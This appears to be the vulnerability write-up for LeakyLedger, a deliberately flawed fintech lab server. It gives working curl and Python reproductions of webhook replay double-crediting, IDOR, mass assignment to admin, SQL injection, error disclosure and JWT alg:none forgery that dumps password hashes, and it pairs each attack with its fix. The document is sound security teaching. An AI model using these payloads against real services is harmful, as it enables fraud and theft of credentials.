# LeakyLedger — vulnerability write-ups

Six deliberate flaws, each exploitable over HTTP against the running server and
fixed in the `-hardened` build. Commands assume the vulnerable server at
`http://127.0.0.1:9090` with `-webhook-secret whsec`. Log in as the demo user to
get a token:

```bash
TOK=$(curl -s -XPOST localhost:9090/api/login -d '{"email":"you@leakyledger.lab","password":"password"}' | jq -r .token)
```

---

## 1. Non-idempotent webhook → double credit (High)

**CWE-837 / API6.** The top-up webhook credits the wallet on *every* delivery and
never records the payment reference, so one payment credited twice (or twenty
times) pays out every time. This is the exact class [ExactChange](https://github.com/theGoodB0rg/exactchange)
automates; here it is in a real app.

**Reproduce** — deliver the same signed payment twice:

```bash
BODY='{"event":"charge.success","data":{"reference":"REF-1","amount":100000,"account":"you@leakyledger.lab","status":"success"}}'
SIG=$(printf '%s' "$BODY" | openssl dgst -sha512 -hmac whsec | awk '{print $2}')
curl -s -XPOST localhost:9090/webhook -H "X-Signature: $SIG" -d "$BODY"   # x2
curl -s localhost:9090/api/wallet -H "Authorization: Bearer $TOK"
```

**Observed:** ₦500 start + one ₦1,000 top-up delivered twice → balance **250000**
(should be 150000). **Fix:** `CreditIdempotent` inserts the reference and credits
in one transaction — a duplicate reference credits nothing.

---

## 2. IDOR / broken object level authorization (High)

**CWE-639 / API1.** `GET /api/transactions/{id}` returns any transaction; the
handler never checks the row belongs to the caller.

```bash
curl -s localhost:9090/api/transactions/1 -H "Authorization: Bearer $TOK"
```

**Observed:** the demo user (id 3) reads the **victim's** (UserID 2) ₦2,500,000
opening credit. **Fix:** `if txn.UserID != caller { 403 }`.

---

## 3. Mass assignment → self-grant admin + balance (High)

**CWE-915 / API3.** Registration binds whatever JSON the client sends, including
`is_admin` and `balance_kobo`.

```bash
curl -s -XPOST localhost:9090/api/register \
  -d '{"email":"attacker@x.lab","password":"p","is_admin":true,"balance_kobo":99999900}'
```

**Observed:** account created as **admin** with **₦999,999**. **Fix:** the
hardened handler ignores privileged fields; only email + password are bound.

---

## 4. Error-based SQL injection (High)

**CWE-89 / API8.** `GET /api/search?ref=` concatenates `ref` into the query. A
quote breaks it and the driver error (plus a query fragment) is returned.

```bash
curl -s "localhost:9090/api/search?ref=%27" -H "Authorization: Bearer $TOK"
```

**Observed:** `500 {"detail":"SQL logic error: unrecognized token: \"'\n ORDER
BY id DESC LIMIT 100\"", ...}`. From here, `UNION`-based extraction of
`users.pass_hash` is possible. **Fix:** `SearchSafe` uses a parameterised query;
input can never change the query's structure. (The lab's SQLite has
`load_extension` disabled, so injection stays within the app's own data — it
cannot reach the host.)

---

## 5. Verbose error disclosure (Medium)

**CWE-209.** Errors return internal detail to the caller — DB errors (see #4),
and panics include the internal message. **Fix:** hardened mode returns a generic
message and a status; detail is logged server-side only. Controlled by the same
flag so you can diff the two responses.

---

## 6. JWT `alg:none` accepted → forge admin (High)

**CWE-347 / API2.** The token verifier honours `{"alg":"none"}` and skips the
signature, so anyone forges a token with `admin:true`. `GET /api/admin/users`
trusts that claim and also leaks every password hash.

**Reproduce** — forge an unsigned admin token and call the admin endpoint:

```python
import base64, json, urllib.request
b64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=").decode()
h = b64(b'{"alg":"none","typ":"JWT"}')
p = b64(json.dumps({"sub":1,"admin":True,"exp":9999999999}).encode())
tok = h + "." + p + "."
req = urllib.request.Request("http://localhost:9090/api/admin/users",
                             headers={"Authorization":"Bearer "+tok})
print(urllib.request.urlopen(req).read().decode())
```

**Observed:** `200` with every user and their password hash. **Fix:** hardened
mode rejects `alg:none`, and the admin gate trusts the **server's** record of
`is_admin`, not the token's claim.

---

## Mobile (Android client)

The companion app (`/android` — see its README) is a real client of this API and
carries its own findings: an **extractable API base URL and embedded key**
(recoverable with `jadx`), **no certificate pinning** (so its traffic is
interceptable and replayable through a proxy, enabling the IDOR/BOLA attacks from
the phone), and a **token stored in plaintext**. Those write-ups live with the
Android module.

---

## Remediation summary

Flip the server to the patched build and re-run every command above — each attack
now fails:

```bash
go run ./cmd/leakyledger -hardened
```

| Flaw | Vulnerable | `-hardened` |
|---|---|---|
| Double-credit | 250000 | 150000 (credited once) |
| IDOR | victim's txn | 403 |
| Mass assignment | admin + ₦999,999 | ignored |
| SQL injection | DB error leaked | parameterised, no leak |
| Verbose errors | internals disclosed | generic message |
| JWT alg:none | hashes dumped | 401 |
